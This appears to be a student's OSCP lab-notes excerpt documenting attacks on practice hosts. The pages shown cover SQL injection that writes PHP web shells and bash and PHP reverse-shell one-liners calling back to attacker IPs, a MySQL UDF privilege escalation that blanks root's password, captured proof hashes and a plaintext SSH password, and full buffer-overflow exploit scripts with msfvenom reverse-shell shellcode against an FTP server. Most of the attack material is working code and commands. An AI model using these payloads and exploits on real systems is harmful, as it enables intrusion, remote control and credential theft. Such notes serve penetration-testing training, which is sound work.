# OSCP PWK Labs - pages 451-480 (10.11.1.252)

> Split from `A2.PWKLabs.pdf`
> Category: `labs`
> Pages: 451-480

## Page 451

I tried to read the "etc/passwd" and was not able to load_file. After playing
around and fuzzing I was missing the " - " after the user_id ( marked as red).

http://10.11.1.252:8000/edit_user.php?user_id=-
7579%20union%20all%20select%201,2,3,4,%22%3C?php`bash%20-
i%20%3E&%20/dev/tcp/10.11.0.72/1234%200%3E&1`;?%3E%22,6%20into%20
OUTFILE%20%27/var/www/html/shell1.php%27


//Successful SQL injection

//The use of the "hex" coder was used to convert "/etc/passwd" to hex as MYSQL
likes HEX but in this case both was tested and they both worked, however a good
exam tip to try it in the hex coder.
http://10.11.1.252:8000/edit_user.php?user_id=-
1%20UNION%20ALL%20SELECT%201,2,3,4,5,load_file(%22/etc/passwd%22)--

//hex version , I added "0x" to the start to ensure it knows is hex

http://10.11.1.252:8000/edit_user.php?user_id=-
1%20UNION%20ALL%20SELECT%201,2,3,4,5,load_file(0x2f6574632f70617373
7764)--+




After looking at the users page in the login and the password file I noticed that the user " j0hn" exist
on both of them.

## Page 452

//web shell – back door

I did try to get a shell reverse shell back but it kept failing however I did get a
"exec command line" webshell back.

http://10.11.1.252:8000/edit_user.php?user_id=-7579 union all select
1,2,3,4,"<?php echo shell_exec($_GET['cmd']);?>",6 into OUTFILE
'/var/www/html/shell.php'
This is injecting shell_exec into the html as "shell.php"




AFter looking at the shell.php is saved by "root" this can be intresting for later on, it shows mysql has
root permissions.


I have tried wget to get files across but non worked there is a proxy firewall in front of it and it
would not work! I have tested this but outputting the result into a so we can view it .

## Page 453

After seeing that we were not able to get the reverse shell working or even a
C99.php so I tried the SSH port which was discovered during my enumeration.




I tried login with j0hn and password :

ssh j0hn@10.11.1.252 -p 22000
password : bzuisJDnuI6WUDl

After enumeration the machine IP is on the Dev network 10.2.2.x

## Page 454

j0hn@timeclock ~]$ netstat -ant
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address                     Foreign Address          State
tcp     0    0 0.0.0.0:3306               0.0.0.0:*               LISTEN
tcp     0    0 0.0.0.0:111                0.0.0.0:*            LISTEN
tcp     0    0 127.0.0.1:631               0.0.0.0:*               LISTEN
tcp     0    0 0.0.0.0:860                0.0.0.0:*            LISTEN
tcp     0    0 :::80               :::*                  LISTEN
tcp     0    0 :::22               :::*                  LISTEN
tcp     0    0 :::443              :::*                   LISTEN
tcp     0 0 ::ffff:10.2.2.218:22            ::ffff:10.11.0.72:54684         ESTABLISHED ///the network
10.2.2.218 ...
tcp     0    0 ::ffff:10.2.2.218:22         ::ffff:10.11.0.72:54664         ESTABLISHED
tcp     0 812 ::ffff:10.2.2.218:22            ::ffff:10.11.0.72:54688        ESTABLISHED
[j0hn@timeclock ~]$
[j0hn@timeclock ~]$
[j0hn@timeclock ~]$ lsb_release -a
LSB Version: :core-3.1-ia32:core-3.1-noarch:graphics-3.1-ia32:graphics-3.1-noarch
Distributor ID: CentOS
Description: CentOS release 5.4 (Final)
Release: 5.4
Codename: Final
[j0hn@timeclock ~]$



The machine even has Nmap this can be used to root other machines within
the dev network .

After enumeration I noticed that the mysql is ran as root and MYSQL is running
version 5.0.77.. this makes it vulnerable to UDF dynamic library

https://www.exploit-db.com/exploits/1518/

After following the instructions I managed to get shell.

// how to work the exploit
The exploit was ran in the /tmp folder.

## Page 455

Made these changes to make it work for me :

mysql> select * from foo into dumpfile '/usr/lib/1518.so';
mysql> select do_system('echo root::0:0:root:/bin/bash > /etc/passwd '); // look into not over
writing the whole "passwd file" use "sed" for find and replace




Good demo to follow :

http://wg135.github.io/blog/2016/08/12/lord-the-root/



//test version of the proof and network-secret

## Page 456

mysql> \! sh
sh-3.2$ id
uid=500 gid=500(j0hn) groups=500(j0hn)
sh-3.2$ cat /etc/passwd
root::0:0:root:/root:/bin/bash
sh-3.2$ su
[root@timeclock tmp]# cd /root
[root@timeclock ~]# ls
network-secret.txt proof.txt
[root@timeclock ~]# cat network-secret.txt
9be35de7610eb55b8c1aeb6e18bf4c9f[
root@timeclock ~]# cat proof.txt
f3e6935371c04420da59db4d1944df1f
[root@timeclock ~]#
[root@timeclock ~]# cat network-secret.txt
9be35de7610eb55b8c1aeb6e18bf4c9f[root@timeclock ~]#
[root@timeclock ~]#
[root@timeclock ~]# useradd behnam behnam



//copy of the password file


root:x:0:0:root:/root:/bin/bashbin:x:1:1:bin:/bin:/sbin/nologindaemon:x:2:2:d
aemon:/sbin:/sbin/nologinadm:x:3:4:adm:/var/adm:/sbin/nologinlp:x:4:7:lp:/v
ar/spool/lpd:/sbin/nologinsync:x:5:0:sync:/sbin:/bin/syncshutdown:x:6:0:shut
down:/sbin:/sbin/shutdownhalt:x:7:0:halt:/sbin:/sbin/haltmail:x:8:12:mail:/var
/spool/mail:/sbin/nologinnews:x:9:13:news:/etc/news:uucp:x:10:14:uucp:/var
/spool/uucp:/sbin/nologinoperator:x:11:0:operator:/root:/sbin/nologingames:
x:12:100:games:/usr/games:/sbin/nologingopher:x:13:30:gopher:/var/gopher:
/sbin/nologinftp:x:14:50:FTP
User:/var/ftp:/sbin/nologinnobody:x:99:99:Nobody:/:/sbin/nologinrpm:x:37:3
7::/var/lib/rpm:/sbin/nologindbus:x:81:81:System message
bus:/:/sbin/nologinapache:x:48:48:Apache:/var/www:/sbin/nologinavahi:x:70:
70:Avahi
daemon:/:/sbin/nologinmailnull:x:47:47::/var/spool/mqueue:/sbin/nologinsm
msp:x:51:51::/var/spool/mqueue:/sbin/nologindistcache:x:94:94:Distcache:/:/
sbin/nologinnscd:x:28:28:NSCD Daemon:/:/sbin/nologinvcsa:x:69:69:virtual
console memory owner:/dev:/sbin/nologinhaldaemon:x:68:68:HAL
daemon:/:/sbin/nologinrpc:x:32:32:Portmapper RPC

## Page 457

user:/:/sbin/nologinrpcuser:x:29:29:RPC Service
User:/var/lib/nfs:/sbin/nologinnfsnobody:x:65534:65534:Anonymous NFS
User:/var/lib/nfs:/sbin/nologinnamed:x:25:25:Named:/var/named:/sbin/nologi
nsshd:x:74:74:Privilege-separated
SSH:/var/empty/sshd:/sbin/nologindovecot:x:97:97:dovecot:/usr/libexec/dove
cot:/sbin/nologinwebalizer:x:67:67:Webalizer:/var/www/usage:/sbin/nologins
quid:x:23:23::/var/spool/squid:/sbin/nologinpcap:x:77:77::/var/arpwatch:/sbin
/nologinavahi-autoipd:x:100:101:avahi-autoipd:/var/lib/avahi-
autoipd:/sbin/nologinmysql:x:27:27:MySQL
Server:/var/lib/mysql:/bin/bashj0hn:x:500:500::/home/j0hn:/bin/bash


//The different attemps of MYSQL
http://10.11.22.142/comment.php?id=738 union all select
1,2,3,4,@@version,6

http://10.11.22.142/comment.php?id=738 union all select
1,2,3,4,@@version,6--


http://10.11.1.252:8000/edit_user.php?user_id=11 order by 1,2,3,4,5,6--


c:/windows/system32/drivers/etc/hosts

Id=738 union select 1,2,3,4,load_file("etc/passwd"),6


http://10.11.1.252:8000/edit_user.php?user_id=-7579 UNION ALL SELECT
1,2,3,4,5,LOAD_FILE(0x2f6574632f706173737764)--+




//backdoor .. this is being created by root

## Page 458

http://10.11.1.252:8000/edit_user.php?user_id=-7579 union all select
1,2,3,4,"<?php echo shell_exec($_GET['cmd']);?>",6 into OUTFILE
'/var/www/html/shell.php'


http://eelsivart.blogspot.co.uk/2011/06/going-from-sql-injection-to-
reverse.html


http://10.11.1.252:8000/shell.php?cmd=pwd

1 2 3 4 /var/www/html 6


bash -i >& /dev/tcp/10.11.0.162/8888 0>&1

php -r '$sock=fsockopen("10.11.0.162",8000);exec("/bin/sh -i <&3 >&3
2>&3");'




//to download a shell

wget http://10.11.0.162/madphp.php; ls -lah



//check the permission and shell.php is on root , but when we execute it is as
"apache" not root

the shell we created is with root permissions




10.11.1.252:8000/edit_user.php?user_id=-7579 union all select 1,2,3,4,"<?php
system(‘mkdir hello’);?>",6 into OUTFILE '/var/www/html/shellrevt.php'

"<?php echo shell_exec('mkdir hello');?>"

## Page 459

//creating mkdir hello

10.11.1.252:8000/edit_user.php?user_id=-7579 union all select 1,2,3,4,"<?php
echo shell_exec('mkdir hello');?>",6--

"<?php echo shell_exec('mkdir hello');?>"

<?php system(‘mkdir hello’);?>",6


https://securism.wordpress.com/oscp-notes-exploitation/


http://10.11.1.252:8000/edit_user.php?user_id=-
7579%20union%20all%20select%201,2,3,4,%22%3C?php echo
shell_exec(mkdir hello);?>".6--




php -r '$sock=fsockopen("10.11.0.162",8000);exec("/bin/sh -i <&3 >&3
2>&3");'


union all select 1,2,3,4,6,user()--



http://eelsivart.blogspot.co.uk/2011/06/going-from-sql-injection-to-
reverse.html

We currently have non interactive web shell make it interactive :

https://github.com/Arrexel/phpbash

https://dook.biz/tag/privesc/

1518.c
Exploit

## Page 460

https://github.com/reider-roque/linpostexp/blob/master/linprivchecker.py




RROR 1064 (42000): You have an error in your SQL syntax; check the manual
that corresponds to your MySQL server version for the right syntax to use near
'/!sh
id' at line 1




10.11.1.234
Thursday, May 24, 2018
12:24 AM




msf auxiliary(scanner/http/wordpress_scanner) > run

[*] Trying 10.11.1.234
[+] 10.11.1.234 running Wordpress 3.3.1
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed



PORT STATE SERVICE VERSION
10443/tcp open http CoreHTTP httpd 0.5.3.1
MAC Address: 00:50:56:B8:D5:6A (VMware)



This is the port that is open to exploit




10.11.1.230 -Kevin
Saturday, May 26, 2018
12:36 PM
Nmap scan shows the port 80 being open on the Windows 7 OS

## Page 461

PORT STATE SERVICE VERSION
80/tcp open http         GoAhead WebServer
| http-methods:
|_ Supported Methods: GET HEAD
|_http-server-header: GoAhead-Webs
| http-title: HP Power Manager
|_Requested resource was http://10.11.1.230/index.asp
135/tcp open msrpc        Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
445/tcp open microsoft-ds Windows 7 Ultimate N 7600 microsoft-ds
(workgroup: WORKGROUP)
3389/tcp open tcpwrapped
| ssl-cert: Subject: commonName=kevin
| Issuer: commonName=kevin
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2018-05-25T11:07:20
| Not valid after: 2018-11-24T11:07:20
| MD5: a935 f470 d281 59a8 e2d7 8d48 37a3 73b4
|_SHA-1: afe0 61df 0fb3 5ade 9fbd c1ee 6e77 cf06 2964 7685
|_ssl-date: 2018-05-26T11:09:04+00:00; -2m17s from scanner time.
49152/tcp open msrpc        Microsoft Windows RPC
49153/tcp open msrpc        Microsoft Windows RPC
49154/tcp open msrpc        Microsoft Windows RPC
49155/tcp open msrpc        Microsoft Windows RPC
49158/tcp open msrpc        Microsoft Windows RPC
49160/tcp open msrpc        Microsoft Windows RPC
MAC Address: 00:50:56:B8:63:FF (VMware)
No exact OS matches for host (If you know what OS is running on it, see
https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.50%E=4%D=5/26%OT=80%CT=1%CU=44638%PV=Y%DS=1%DC=
D%G=Y%M=005056%T
OS:M=5B0940E8%P=i686-pc-linux-
gnu)SEQ(SP=106%GCD=1%ISR=109%TI=I%TS=7)OPS(O1
OS:=M529NW8ST11%O2=M529NW8ST11%O3=M529NW8NNT11%O4=M529N
W8ST11%O5=M529NW8ST1

## Page 462

OS:1%O6=M529ST11)WIN(W1=2000%W2=2000%W3=2000%W4=2000%W5=2
000%W6=2000)ECN(R=
OS:Y%DF=Y%T=80%W=2000%O=M529NW8NNS%CC=N%Q=)T1(R=Y%DF=Y%T=
80%S=O%A=S+%F=AS%R
OS:D=0%Q=)T2(R=N)T3(R=N)T4(R=N)T5(R=Y%DF=Y%T=80%W=0%S=Z%A=S+%F
=AR%O=%RD=0%Q
OS:=)T6(R=N)T7(R=N)U1(R=Y%DF=N%T=80%IPL=164%UN=0%RIPL=G%RID=G%
RIPCK=G%RUCK=
OS:G%RUD=G)IE(R=Y%DFI=N%T=80%CD=Z)

Uptime guess: 0.002 days (since Sat May 26 07:08:09 2018)
Network Distance: 1 hop
TCP Sequence Prediction: Difficulty=262 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: KEVIN; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -2m17s, deviation: 0s, median: -2m17s
| nbstat: NetBIOS name: KEVIN, NetBIOS user: <unknown>, NetBIOS MAC:
00:50:56:b8:63:ff (VMware)
| Names:
| KEVIN<20>          Flags: <unique><active>
| KEVIN<00>          Flags: <unique><active>
| WORKGROUP<00>            Flags: <group><active>
|_ WORKGROUP<1e>            Flags: <group><active>
| smb-os-discovery:
| OS: Windows 7 Ultimate N 7600 (Windows 7 Ultimate N 6.1)
| OS CPE: cpe:/o:microsoft:windows_7::-
| Computer name: kevin
| NetBIOS computer name: KEVIN\x00
| Workgroup: WORKGROUP\x00
|_ System time: 2018-05-26T04:09:05-07:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server supports SMBv2 protocol

TRACEROUTE

## Page 463

HOP RTT   ADDRESS
1 102.79 ms 10.11.1.230


The login web page had HR Manager on v 4.2 with the default password of "
admin , admin" enabled me to login




After some research I was able to detect an exploit for the HR power manager
which is a buffer overflow attacking the "formexportdatalogs"
Below you can see the bufferover flow was tweaked in order for it to work .

## Page 464

The exploit work as intended and I was able to get a reverse shell back, the
user privilege was nt authroity\system as root

Below you can see the proof and the network-secret.txt

## Page 465

We can see that this machine can be used to access the I.T network as it
currently has the correct routes in place

## Page 466

//proof .txt

## Page 467

perable program or batch file.

C:\Users\Administrator\Desktop>type network-secret.txt
type network-secret.txt
7eab8563146f16140c769072580cbcb3
C:\Users\Administrator\Desktop>

C:\Users\Administrator\Desktop>type proof.txt
type proof.txt
23f593ad681e37456293e932fd4275d8

C:\Users\Administrator\Desktop>

C:\Users\Administrator\Desktop>whoami
whoami
nt authority\system

C:\Users\Administrator\Desktop>hostname
hostname
kevin

C:\Users\Administrator\Desktop>ipconfig
ipconfig

Windows IP Configuration




Float ftp free
Saturday, June 2, 2018
1:48 PM


The below skeleton was used to fuzz the ftp user name :

#!/usr/bin/python
import socket
import sys

junk='A' * 1000

## Page 468

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close


//application crashes we inspect the EIP and the ESP and its all A

We then use pattern_create

/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 1000
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9
Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9A
e0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag
1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1
Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4A
k5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5A
m6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4A
o5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4A
q5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6
As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7A
u8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw
7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7A
y8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba
9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd
0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0B
f1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2B

//apply it to the fuzz script

#!/usr/bin/python
import socket
import sys

## Page 469

junk='Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab
8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8
Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9A
g0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai
0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3
Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4
Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3
Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3
Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4A
s5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au
6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5A
w6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay
6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7
Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8
Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be
9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh
1Bh2B'

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close


//we then use the EIP offset against the pattern_offset to get the exact bytes
before the EIP

/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q
37684136
//it works perfect coz it over writes it with B and then 400 bytes of C
//inspect the ESP and EIP


#!/usr/bin/python
import socket

## Page 470

import sys

junk='A' * 230 + 'b' * 4 + 'c' * 400

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close


//we then need to detect the bad characters so we put the below and then
delete any bad characters based on the results of the ESP if it skipped
anything


#!/usr/bin/python
import socket
import sys

badchar = (
"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0b\x0e\x0f\x10"
"\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20"
"\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30"
"\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40"
"\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50"
"\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60"
"\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70"
"\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80"
"\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90"
"\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0"
"\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0"
"\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0"
"\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0"
"\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0"
"\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0"

## Page 471

"\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff" )

junk='A' * 230 + 'b' * 4 + badchar

#junk='A' * 230 + 'b' * 4 + 'c' * 400

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close

Bad characters : "\xd7\x30\x9d\x7c"


Make the shellcode :

msfvenom -p windows/shell_reverse_tcp LHOST=192.168.110.134 LPORT=443
EXITFUNC=thread -f c –e x86/shikata_ga_nai -b "x0a\x0c\x00\x0a\x0d"

//Mona to find JMP ESP for the EIP to jump too

Try this for searching for the jmp esp:

!mona jmp -r esp
!mona jmp -r esp –cpb '\x00\x0a\x0d ->

When you click on it if it points you too JMP ESP then we are good
Copy the value of JMP ESP
C9D30D7 FFE4            JMP ESP

## Page 472

//The use of the value of the JMP ESP is converted to little endian then used
instead of the B (EIP) pointer. Then add the shellcode to it and also add about
20 bytes of padding ( "\x90" * 20 )



#!/usr/bin/python
import socket
import sys
shellcode = (

## Page 473

"\xd9\xc5\xbd\xde\x50\x9b\x1c\xd9\x74\x24\xf4\x5b\x31\xc9\xb1"
"\x52\x31\x6b\x17\x83\xeb\xfc\x03\xb5\x43\x79\xe9\xb5\x8c\xff"
"\x12\x45\x4d\x60\x9a\xa0\x7c\xa0\xf8\xa1\x2f\x10\x8a\xe7\xc3"
"\xdb\xde\x13\x57\xa9\xf6\x14\xd0\x04\x21\x1b\xe1\x35\x11\x3a"
"\x61\x44\x46\x9c\x58\x87\x9b\xdd\x9d\xfa\x56\x8f\x76\x70\xc4"
"\x3f\xf2\xcc\xd5\xb4\x48\xc0\x5d\x29\x18\xe3\x4c\xfc\x12\xba"
"\x4e\xff\xf7\xb6\xc6\xe7\x14\xf2\x91\x9c\xef\x88\x23\x74\x3e"
"\x70\x8f\xb9\x8e\x83\xd1\xfe\x29\x7c\xa4\xf6\x49\x01\xbf\xcd"
"\x30\xdd\x4a\xd5\x93\x96\xed\x31\x25\x7a\x6b\xb2\x29\x37\xff"
"\x9c\x2d\xc6\x2c\x97\x4a\x43\xd3\x77\xdb\x17\xf0\x53\x87\xcc"
"\x99\xc2\x6d\xa2\xa6\x14\xce\x1b\x03\x5f\xe3\x48\x3e\x02\x6c"
"\xbc\x73\xbc\x6c\xaa\x04\xcf\x5e\x75\xbf\x47\xd3\xfe\x19\x90"
"\x14\xd5\xde\x0e\xeb\xd6\x1e\x07\x28\x82\x4e\x3f\x99\xab\x04"
"\xbf\x26\x7e\x8a\xef\x88\xd1\x6b\x5f\x69\x82\x03\xb5\x66\xfd"
"\x34\xb6\xac\x96\xdf\x4d\x27\x59\xb7\x23\x31\x31\xca\xbb\x3c"
"\x79\x43\x5d\x54\x6d\x02\xf6\xc1\x14\x0f\x8c\x70\xd8\x85\xe9"
"\xb3\x52\x2a\x0e\x7d\x93\x47\x1c\xea\x53\x12\x7e\xbd\x6c\x88"
"\x16\x21\xfe\x57\xe6\x2c\xe3\xcf\xb1\x79\xd5\x19\x57\x94\x4c"
"\xb0\x45\x65\x08\xfb\xcd\xb2\xe9\x02\xcc\x37\x55\x21\xde\x81"
"\x56\x6d\x8a\x5d\x01\x3b\x64\x18\xfb\x8d\xde\xf2\x50\x44\xb6"
"\x83\x9a\x57\xc0\x8b\xf6\x21\x2c\x3d\xaf\x77\x53\xf2\x27\x70"
"\x2c\xee\xd7\x7f\xe7\xaa\xf8\x9d\x2d\xc7\x90\x3b\xa4\x6a\xfd"
"\xbb\x13\xa8\xf8\x3f\x91\x51\xff\x20\xd0\x54\xbb\xe6\x09\x25"
"\xd4\x82\x2d\x9a\xd5\x86")

#junk='A' * 230 + 'b' * 4 + badchar

junk='A' * 230 + '\xd7\x30\x9d\x7c' + "\x90" * 20 + shellcode

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)a
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close

## Page 474

Cessaer FTP
Saturday, June 2, 2018
2:40 PM




Vuln server
Saturday, June 2, 2018
6:14 PM


#!/usr/bin/python

import socket
import os
import sys

host="192.168.110.138"
port=9999

buffer = "TRUN /.:/" + "A" * 4000

expl = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
expl.connect((host, port))
expl.send(buffer)
expl.close()
#!/usr/bin/python

import socket
import os
import sys

host="192.168.110.138"
port=9999

junk =
'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9
Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9A
e0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag
1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1

## Page 475

Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4A
k5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5A
m6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4A
o5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4A
q5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6
As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7A
u8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw
7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7A
y8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba
9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd
0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0B
f1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2B
h3Bh4Bh5Bh6Bh7Bh8Bh9Bi0Bi1Bi2Bi3Bi4Bi5Bi6Bi7Bi8Bi9Bj0Bj1Bj2Bj3Bj4Bj5Bj
